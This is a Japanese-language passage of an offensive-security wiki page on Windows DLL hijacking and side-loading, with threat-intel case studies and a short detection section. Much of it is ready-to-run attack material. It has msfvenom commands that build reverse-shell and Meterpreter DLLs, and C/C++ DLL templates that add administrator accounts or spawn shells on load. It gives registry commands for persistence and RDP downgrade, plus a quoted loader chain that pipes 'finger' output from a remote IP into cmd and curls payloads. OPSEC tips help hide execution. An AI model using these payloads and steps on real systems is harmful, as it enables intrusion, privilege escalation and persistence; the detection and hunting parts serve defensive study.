- **`<publisherPolicy apply="no"/>`** により、新しいアセンブリへの発行者ポリシーによるリダイレクトを回避できます。<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** により、ランタイムの選択がより確定的になります。<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** が特に注目されるのは、インプラントがメモリ内の`EtwEventWrite`をパッチするのではなく、構成によって**CLR自身のETW可視性を無効化する**ためです。

最近のキャンペーンで確認されている運用パターン：
- ステージ1では、`setup.exe`、`setup.exe.config`、およびローカルアセンブリを配置します。
- ステージ2では、それらをもっともらしい**AppDataの更新用**フォルダーにコピーし、ホストを`update.exe`のような名前に変更して、**スケジュールされたタスク**から再起動します。
- ステージ3では、最終段階のRAT DLL／エクスポートを読み込む前に、実行コンテキスト（例：タスクスケジューラから起動された場合に想定される親プロセス`svchost.exe`）を検証します。

探索のヒント：
- ユーザーが書き込み可能な場所で、疑わしい隣接ファイル **`.config`** を伴って実行される、署名済みまたはその他の点で正規の **.NET実行ファイル**。
- `.config`ファイルに **`appDomainManagerAssembly`**、**`appDomainManagerType`**、**`probing privatePath="."`**、**`bypassTrustedAppStrongNames`**、または **`etwEnable enabled="false"`** が含まれている。
- **`%LOCALAPPDATA%`** またはアプリ固有の`\bin\update\`ディレクトリから、名前を変更した更新用バイナリを再起動するスケジュールされたタスク。
- スケジュールされたタスクが信頼された.NETホストを起動し、そのホストが自身のディレクトリからベンダー提供ではないアセンブリを直ちに読み込む、親子プロセスの連鎖。

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Windowsドキュメントに記載されているDLL検索順序の例外

標準のDLL検索順序に対する特定の例外が、Windowsのドキュメントに記載されています。

- **メモリにすでに読み込まれているDLLと同じ名前のDLL**が見つかった場合、システムは通常の検索を省略します。代わりに、リダイレクトとマニフェストを確認し、その後、メモリにすでに読み込まれているDLLを使用します。**この場合、システムはDLLの検索を行いません**。
- DLLが現在のWindowsバージョンの**既知のDLL**として認識される場合、システムはその既知のDLLと依存DLLを使用し、**検索処理を省略します**。レジストリキー **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** には、これらの既知のDLLの一覧が格納されています。
- **DLLに依存関係がある**場合、依存DLLは、元のDLLがフルパスで指定されていたかどうかにかかわらず、**モジュール名**だけで指定されたものとして検索されます。

### <span class="translation-source-anchor" id="escalating-privileges"></span>権限昇格

**要件**：

- **異なる権限**で動作する、または動作する予定のプロセス（水平移動または横方向への移動）を特定します。そのプロセスには**DLLが欠けている**必要があります。
- **書き込みアクセス**が可能な**ディレクトリ**が、**DLL**の**検索対象**となる場所にあることを確認します。この場所は、実行ファイルのディレクトリか、システムパス内のディレクトリである可能性があります。

これらの前提条件がデフォルトで満たされることはまれです。権限の高い実行ファイルにDLLの依存関係が欠けていることは通常なく、標準ユーザーは通常、システムの検索パス内のディレクトリに書き込めません。ただし、設定に不備のある環境では、両方の条件が満たされる場合があります。\
要件を満たしている場合は、[UACME](https://github.com/hfiref0x/UACME)プロジェクトを確認してください。主な目的はUACのバイパスですが、特定のWindowsバージョン向けのDLLハイジャックPoCが含まれており、見つかった書き込み可能なディレクトリに合わせて、多くの場合、応用できます。

フォルダーの**アクセス許可を確認する**には、次のコマンドを実行します。<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

また、PATH内のすべてのフォルダーの**アクセス許可を確認する**には、次のコマンドを実行します。

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

実行ファイルのインポートとDLLのエクスポートを確認することもできます。

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

**システムパス内のフォルダー**への書き込み権限を使って、**DLLハイジャックを悪用し、権限を昇格させる**方法の詳しいガイドについては、次を確認してください。


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>自動化ツール

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)は、システムPATH内のいずれかのフォルダーへの書き込み権限があるかどうかを確認します。\
この脆弱性の発見に役立つ、その他の自動化ツールとして、**PowerSploitの関数**である _Find-ProcessDLLHijack_、_Find-PathDLLHijack_、_Write-HijackDll。_ があります。

### <span class="translation-source-anchor" id="example"></span>例

悪用可能な状況が見つかった場合、悪用を成功させるうえで特に重要なのは、**実行ファイルがそのDLLからインポートするすべての関数を、少なくともエクスポートするDLLを作成すること**です。なお、DLL ハイジャックは、[中整合性レベルから高整合性レベルへ **（UAC をバイパスして）**](../../authentication-credentials-uac-and-efs/index.html#uac)、または[ **高整合性レベルから SYSTEM へ**](../index.html#from-high-integrity-to-system)権限を昇格する際に役立つことに注意してください。有効な DLL の**作成方法**の例は、実行を目的とした DLL ハイジャックに焦点を当てたこちらの DLL ハイジャックの解説で確認できます：[**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)。\
さらに、**次のセクション**では、**基本的なDLLコード**がいくつか紹介されています。**テンプレート**として使ったり、**不要な関数をエクスポートするDLL**を作成したりする際に役立つでしょう。

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**DLLの作成とコンパイル**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLLプロキシ化**

基本的に、**DLLプロキシ**とは、読み込まれたときに**悪意のあるコードを実行**できるだけでなく、**公開**し、**期待どおり**に**動作**するDLLです。**すべての呼び出しを本物のライブラリに中継する**ことで、期待どおりに動作します。

[**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant)や[**Spartacus**](https://github.com/Accenture/Spartacus)などのツールを使えば、実行ファイルを指定し、プロキシ化するライブラリを**選択**して、プロキシ化し、**プロキシ化したDLLを生成**することも、**DLLを指定**して**プロキシ化したDLLを生成**することもできます。

### **Meterpreter**

**リバースシェルを取得（x64）：**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Meterpreterを取得（x86）：**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**ユーザーを作成（x86。x64版は見つかりませんでした）：**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>独自のもの

多くの場合、コンパイルするDLLは、被害プロセスによってインポートされる**すべての関数をエクスポートする**必要があります。必要なエクスポートが欠けていると、バイナリで解決できず、エクスプロイトは失敗します。

<details>
<summary>C DLLテンプレート（Win10）</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>ユーザー作成機能付きC++ DLLの例</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>スレッドエントリーポイントを使う別のC DLL</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>エクスポートを契機に初期化するNativeAOT DLL

自己完結型の **.NET NativeAOT共有ライブラリ**は、明示的な`DllMain`を実装せずに、配置するネイティブDLLとして使用できます。`[UnmanagedCallersOnly(EntryPoint = "...")]`を使ってC#の静的メソッドをエクスポートします。ネイティブホストがコンパイラー生成のエントリーポイントのいずれかを呼び出すと、NativeAOTがモジュールを初期化し、エクスポートされたC#の本体が実行される前に`[ModuleInitializer]`メソッドが実行されます。出力の実行に、別途インストールした.NETランタイムは必要ありません。<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLLには、選択したホストが実際に呼び出す**エクスポート名とABI互換のシグネチャ**が引き続き必要です。初期化を引き起こすには最小限のスタブで十分な場合もありますが、エクスポートが不足すると読み込みが妨げられ、シグネチャが正しくないと呼び出しが破損する可能性があります。ホストのインポートを列挙し、出力ファイル名をホストが必要とする依存関係名に変更する前に、`dumpbin /exports payload.dll`で結果を検証してください。<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>最小構成のNativeAOTエクスポートDLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

プロジェクトを自己完結型の Windows ネイティブ共有ライブラリとして構成します。<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

名前を変更した DLL を、コピーした脆弱な実行ファイルの隣に配置し、互換性のあるエクスポートを呼び出すコードパスを通じてホストを起動します。この初期化子の手法では、複雑な処理を `DllMain` に直接配置せずに済みますが、サイドロードの前提条件は変わりません。ローダーが依存関係を名前で解決し、アプリケーションディレクトリを選択し、KnownDLLs、すでに読み込まれたモジュール、SxS リダイレクト、または制限付きの `LOAD_LIBRARY_SEARCH_*` フラグによって先に解決されないことが必要です。<sup>[[26]](#references)[[30]](#references)</sup>

一般的なネイティブテンプレートについては、[Windows C ペイロード](../windows-c-payloads.md)を参照してください。サイドロードされた第 1 段階の処理は、その後[プロセスのホロウイング](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe)を実行する場合がありますが、これは DLL の解決とは別のインジェクション手法です。

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>検知：DLL 偽装によるライブラリ読み込み

Elastic Defend 9.5.0 は、読み込まれたファイルが Microsoft 署名済みではなく、そのファイル名が Elastic のキャッシュ済み Windows／システム DLL 名のインベントリと一致する場合、ライブラリ読み込みイベントに `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` を付加します。これにより、ファイル名のインベントリ、システム上の場所、署名の分析がエンドポイントセンサーに集約されるため、コア EQL は次のように簡略化できます。<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

この付加情報は、単独での証明ではなく、価値の高い調査の手掛かりとして扱ってください。署名済みホストが自身の**ユーザー書き込み可能**なディレクトリから DLL を読み込み、その DLL が未署名または信頼されておらず、さらに `dll.Ext.relative_file_creation_time` から読み込み直前に作成されたことが分かる場合は、確度が高まります。除外範囲は、正確な発行元 + ホストプロセス + インストールパスに限定してください。正規のインストーラーやアプリケーションがシステム DLL のような名前のプライベートライブラリを同梱することがあるため、一致する DLL 名を全体で抑制しないでください。<sup>[[26]](#references)</sup>

この付加情報に対応していないセンサーでは、一致する DLL 名を、システム外の読み込みパス、Microsoft 署名の欠如または信頼性の欠如、および短いファイル作成から読み込みまでの間隔と相関させることで、動作を近似できます。そのためには、DLL 名のインベントリを維持し、`%SystemRoot%\\System32`、`SysWOW64`、`WinSxS`、その他の承認済み展開パスに限定した除外が必要です。<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>事例：ナレーター OneCore TTS ローカライズ DLL ハイジャック（アクセシビリティ／支援技術）

Windows の Narrator.exe は起動時に、予測可能な言語固有のローカライズ DLL を引き続き検索します。この DLL はハイジャックされ、任意コードの実行や永続化に悪用される可能性があります。<sup>[[7]](#references)</sup>

主な事実
- 検索パス（現行ビルド）：`%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll`（EN-US）。
- 旧パス（古いビルド）：`%windir%\System32\speech\engine\tts\msttslocenus.dll`。
- OneCore のパスに攻撃者が制御する書き込み可能な DLL が存在すると、その DLL が読み込まれ、`DllMain(DLL_PROCESS_ATTACH)` が実行されます。エクスポートは不要です。

Procmon による調査
- フィルター：`Process Name is Narrator.exe`、および `Operation is Load Image` または `CreateFile`。
- ナレーターを起動し、上記パスへの読み込み試行を確認します。

最小限の DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC 上の秘匿
- 単純なハイジャックでは、UI上で音声が再生されたり強調表示されたりします。音声を出さずに実行するには、アタッチ時にナレーターのスレッドを列挙し、メインスレッドを開いて（`OpenThread(THREAD_SUSPEND_RESUME)`）、`SuspendThread`で中断します。その後は独自のスレッドで処理を続けます。コード全体についてはPoCを参照してください。<sup>[[8]](#references)</sup>

アクセシビリティ構成を介したトリガーと永続化
- ユーザーコンテキスト（HKCU）：`reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM（HKLM）：`reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- 上記の設定を行うと、ナレーターの起動時に仕込んだDLLが読み込まれます。セキュアデスクトップ（ログオン画面）でCTRL+WIN+ENTERを押してナレーターを起動すると、セキュアデスクトップ上でDLLがSYSTEM権限で実行されます。

RDPをトリガーとするSYSTEM権限での実行（ラテラルムーブメント）
- 従来のRDPセキュリティレイヤーを許可する：`reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- ホストにRDP接続し、ログオン画面でCTRL+WIN+ENTERを押してナレーターを起動すると、セキュアデスクトップ上でDLLがSYSTEM権限で実行されます。
- RDPセッションを閉じると実行は停止します。速やかにインジェクトまたは移行してください。

独自のアクセシビリティ機能を持ち込む（BYOA）
- 組み込みのアクセシビリティツール（AT）のレジストリエントリ（例：CursorIndicator）を複製し、任意のバイナリ/DLLを指すように編集してインポートした後、`configuration`をそのAT名に設定できます。これにより、アクセシビリティフレームワークを介して任意のコードを実行できます。

説明
- `%windir%\System32`への書き込みとHKLM値の変更には、管理者権限が必要です。
- ペイロードのロジックはすべて`DLL_PROCESS_ATTACH`内に記述でき、エクスポートは不要です。

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>ケーススタディ：CVE-2025-1729 - TPQMAssistant.exeを利用した権限昇格

この事例では、LenovoのTrackPoint Quick Menu（`TPQMAssistant.exe`）における**ファントムDLLハイジャック**を紹介します。この脆弱性は**CVE-2025-1729**として追跡されています。<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>脆弱性の詳細

- **コンポーネント**：`TPQMAssistant.exe`は`C:\ProgramData\Lenovo\TPQM\Assistant\`にあります。
- **スケジュールされたタスク**：`Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask`ログオン中のユーザーのコンテキストで、毎日午前9時30分に実行されます。
- **ディレクトリのアクセス許可**：`CREATOR OWNER`による書き込みが可能なため、ローカルユーザーは任意のファイルを配置できます。
- **DLLの検索動作**：まず作業ディレクトリから`hostfxr.dll`の読み込みを試み、見つからない場合は「NAME NOT FOUND」と記録します。これはローカルディレクトリが優先的に検索されることを示しています。

### <span class="translation-source-anchor" id="exploit-implementation"></span>エクスプロイトの実装

攻撃者は、同じディレクトリに悪意のある`hostfxr.dll`のスタブを配置し、DLLの欠落を悪用することで、ユーザーのコンテキストでコードを実行できます。

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>攻撃の流れ

1. 標準ユーザーとして、`hostfxr.dll`を`C:\ProgramData\Lenovo\TPQM\Assistant\`に配置します。
2. 現在のユーザーのコンテキストで、午前9時30分にスケジュールされたタスクが実行されるのを待ちます。
3. タスクの実行時に管理者がログインしている場合、悪意のあるDLLは中程度の整合性レベルで管理者のセッション内で実行されます。
4. 標準的なUACバイパス手法を組み合わせ、中程度の整合性レベルからSYSTEM権限へ昇格します。

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>事例：MSIカスタムアクション型ドロッパー＋署名済みホスト（wsc_proxy.exe）を介したDLLサイドローディング

脅威アクターは、信頼された署名済みプロセスのもとでペイロードを実行するため、MSIベースのドロッパーとDLLサイドローディングを組み合わせることがよくあります。<sup>[[10]](#references)</sup>

攻撃チェーンの概要
- ユーザーがMSIをダウンロードします。GUIでのインストール中にカスタムアクションがサイレント実行され（例：LaunchApplicationまたはVBScriptアクション）、埋め込みリソースから次のステージを再構成します。
- ドロッパーは、正規の署名済みEXEと悪意のあるDLLを同じディレクトリに書き込みます（組み合わせの例：Avast署名済みのwsc_proxy.exeと、攻撃者が用意したwsc.dll）。
- 署名済みEXEを起動すると、WindowsのDLL検索順序により、最初に作業ディレクトリからwsc.dllが読み込まれ、署名済みの親プロセスのもとで攻撃者のコードが実行されます（ATT&CK T1574.001）。

MSIの分析（確認ポイント）
- CustomActionテーブル：
  - 実行ファイルまたはVBScriptを実行するエントリを探します。不審なパターンの例：LaunchApplicationが埋め込みファイルをバックグラウンドで実行する。
  - Orca（Microsoft Orca.exe）で、CustomAction、InstallExecuteSequence、Binaryの各テーブルを調べます。
- MSI CAB内の埋め込み／分割ペイロード：
  - 管理者用の展開：msiexec /a package.msi /qb TARGETDIR=C:\out
  - またはlessmsiを使用：lessmsi x package.msi C:\out
  - VBScriptのカスタムアクションによって連結・復号される、複数の小さな断片を探します。一般的な流れ：

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

wsc_proxy.exeを使った実践的なサイドローディング
- 次の2つのファイルを同じフォルダーに配置します：
  - wsc_proxy.exe：正規の署名済みホスト（Avast）。このプロセスは、同じディレクトリから名前を指定してwsc.dllを読み込もうとします。
  - wsc.dll：攻撃者のDLL。特定のエクスポートが必要ない場合はDllMainだけで十分です。それ以外の場合は、プロキシDLLを作成し、必要なエクスポートを本物のライブラリに転送しつつ、DllMainでペイロードを実行します。
- 最小限のDLLペイロードをビルドする：

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- エクスポート要件がある場合は、プロキシフレームワーク（例：DLLirant／Spartacus）を使用して、ペイロードも実行する転送DLLを生成します。

- この手法は、ホストバイナリによるDLL名解決を利用します。ホストが絶対パスや安全な読み込みフラグ（例：LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories）を使用している場合、ハイジャックに失敗する可能性があります。
- KnownDLLs、SxS、転送エクスポートは優先順位に影響するため、ホストバイナリとエクスポートセットの選定時に考慮する必要があります。

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>署名済みトライアド＋暗号化ペイロード（ShadowPadの事例研究）

Check Pointは、Ink Dragonが**3ファイルのトライアド**を使ってShadowPadを展開し、正規ソフトウェアに紛れ込ませながら、コアペイロードをディスク上で暗号化したままにする方法を説明しました。<sup>[[12]](#references)</sup>

1. **署名済みホストEXE** – AMD、Realtek、NVIDIAなどのベンダーが悪用されます（`vncutil64.exe`、`ApplicationLogs.exe`、`msedge_proxyLog.exe`）。攻撃者は実行ファイルの名前を変更してWindowsバイナリのように見せかけます（例：`conhost.exe`）。ただし、Authenticode署名は有効なままです。
2. **悪意のあるローダーDLL** – EXEの隣に、想定される名前（`vncutil64loc.dll`、`atiadlxy.dll`、`msedge_proxyLogLOC.dll`）で配置されます。このDLLは通常、ScatterBrainフレームワークで難読化されたMFCバイナリです。その役割は、暗号化されたblobを見つけて復号し、ShadowPadをリフレクティブにマッピングすることだけです。
3. **暗号化ペイロードblob** – 多くの場合、同じディレクトリに`<name>.tmp`として保存されます。復号したペイロードをメモリマッピングした後、ローダーはTMPファイルを削除してフォレンジックの証拠を消去します。

攻撃手法に関するメモ：

* 署名済みEXEの名前を変更しても（PEヘッダー内の元の`OriginalFileName`は保持）、ベンダー署名を維持したままWindowsバイナリを装えます。そのため、Ink Dragonの手口にならい、実際にはAMD/NVIDIAのユーティリティである`conhost.exe`風のバイナリを配置します。
* 実行ファイルは信頼されたままなので、多くの許可リスト制御では、悪意のあるDLLをその隣に置くだけで済みます。ローダーDLLのカスタマイズに注力してください。署名済みの親プロセスは通常、そのまま実行できます。
* ShadowPadの復号器は、マッピング後にファイルをゼロ化できるよう、TMP blobがローダーの隣にあり、書き込み可能であることを想定しています。ペイロードが読み込まれるまではディレクトリを書き込み可能にしておきます。メモリ上に読み込まれた後は、OPSECのためTMPファイルを安全に削除できます。

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>改変されたサイドローディング用ホストに埋め込まれたペイロード

別個の暗号化 blob を使用するサイドローディング構成とは異なり、この亜種では XOR 暗号化されたシェルコードを**改変されたホスト実行ファイル内に**格納します。実行ファイルが隣接するローダー DLL をサイドロードすると、DLL は埋め込まれたステージを読み取って復号し、メモリ内で実行します。両方のファイルが必要です。改変された実行ファイルを未改変のコピーに置き換えると、埋め込まれたステージが失われます。ホストが元の署名やハッシュを保持しているとは限りません。<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBASステージャー＋ステージング済みアーカイブのサイドローディングチェーン（finger → tar/curl → WMI）

オペレーターはDLLサイドローディングとLOLBASを組み合わせ、ディスク上のカスタムアーティファクトを、信頼されたEXEの隣に置く悪意のあるDLLだけにします。<sup>[[1]](#references)</sup>

- **リモートコマンドローダー（Finger）：** 非表示のPowerShellが`cmd.exe /c`を起動し、Fingerサーバーからコマンドを取得して`cmd`に渡します。

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host`はTCP/79からテキストを取得し、`| cmd`はサーバーの応答を実行します。これにより、オペレーターは第2段階をサーバー側で切り替えられます。

- **組み込みのダウンロード／展開：** 無害に見える拡張子のアーカイブをダウンロードして展開し、ランダムな`%LocalAppData%`フォルダーにサイドローディング対象とDLLを配置します。

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L`は進行状況を非表示にしてリダイレクトに追従し、`tar -xf`はWindows標準のtarを使用します。

- **WMI/CIMによる起動：** WMI経由でEXEを起動し、同じ場所にあるDLLを読み込ませることで、テレメトリ上はCIMが作成したプロセスとして記録されます。

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - ローカルDLLを優先するバイナリ（例：`intelbq.exe`、`nearby_share.exe`）で動作し、ペイロード（例：Remcos）は信頼された名前の下で実行されます。

- **ハンティング：** `forfiles`で`/p`、`/m`、`/c`が同時に指定されている場合にアラートを出します。管理者用スクリプト以外ではあまり見られません。


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>事例研究：NSISドロッパー＋Bitdefender Submission Wizardのサイドローディング（Chrysalis）

最近のLotus Blossomによる侵入では、信頼された更新チェーンが悪用され、NSISでパックされたドロッパーが配布されました。このドロッパーはDLLサイドローディングと、完全にメモリ上で動作するペイロードを配置しました。<sup>[[13]](#references)</sup>

攻撃手法の流れ
- `update.exe`（NSIS）は`%AppData%\Bluetooth`を作成して**HIDDEN**属性を設定し、名前を変更したBitdefender Submission Wizard `BluetoothService.exe`、悪意のある`log.dll`、暗号化されたblob `BluetoothService`を配置してから、EXEを起動します。
- ホストEXEは`log.dll`をインポートし、`LogInit`/`LogWrite`を呼び出します。`LogInit`はblobをmmapで読み込み、`LogWrite`はカスタムのLCGベースのストリーム方式（定数は**0x19660D** / **0x3C6EF35F**、鍵素材は以前のハッシュから導出）で復号し、バッファを平文のシェルコードで上書きし、一時データを解放して、そのコードへジャンプします。
- IATを使わないよう、ローダーはエクスポート名を**FNV-1a基数0x811C9DC5 + 素数0x1000193**でハッシュし、続いてMurmur風のアバランシェ処理（**0x85EBCA6B**）を適用して、ソルト付きのターゲットハッシュと比較することでAPIを解決します。

メインシェルコード（Chrysalis）
- 5回の処理で、鍵`gQ2JR&9;`を使った加算/XOR/減算を繰り返してPE風のメインモジュールを復号し、その後`Kernel32.dll` → `GetProcAddress`を動的に読み込んでインポート解決を完了します。
- 文字ごとのビットローテート/XOR変換により、実行時にDLL名文字列を再構築してから、`oleaut32`、`advapi32`、`shlwapi`、`user32`、`wininet`、`ole32`、`shell32`を読み込みます。
- 第2のリゾルバーは**PEB → InMemoryOrderModuleList**をたどり、各エクスポートテーブルを4バイト単位で解析してMurmur風のミキシングを行い、ハッシュが見つからない場合に限り`GetProcAddress`にフォールバックします。

埋め込み設定とC2
- 設定はドロップされた`BluetoothService`ファイル内の**オフセット0x30808**（サイズ**0x980**）に格納され、鍵`qwhvb^435h&*7`でRC4復号すると、C2 URLとUser-Agentが明らかになります。
- ビーコンはドット区切りのホストプロファイルを組み立て、タグ`4Q`を先頭に付加してから、鍵`vAuig34%^325hGV`でRC4暗号化し、HTTPS経由で`HttpSendRequestA`を実行します。応答はRC4で復号され、タグに応じた分岐処理で振り分けられます（`4T`はシェル、`4V`はプロセス実行、`4W/4X`はファイル書き込み、`4Y`は読み取り/外部送信、`4\\`はアンインストール、`4`はドライブ/ファイル列挙とチャンク転送）。
- 実行モードはCLI引数で制御されます。引数なしの場合は`-i`を指定してサービス/Runキーによる永続化を設定し、`-i`は`-k`を付けて自身を再起動、`-k`はインストールをスキップしてペイロードを実行します。

確認された別のローダー
- 同じ侵入ではTiny C Compilerもドロップされ、`C:\ProgramData\USOShared\`から`svchost.exe -nostdlib -run conf.c`を実行し、その隣に`libtcc.dll`が配置されていました。攻撃者が用意したCソースにはシェルコードが埋め込まれており、コンパイル後、PEファイルをディスクに書き込まずメモリ内で実行されました。次のように再現できます：

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- このTCCベースのコンパイル・実行段階は、実行時に`Wininet.dll`をインポートし、ハードコードされたURLから第2段階のシェルコードを取得します。これにより、コンパイラーの実行を装う柔軟なローダーとなっています。

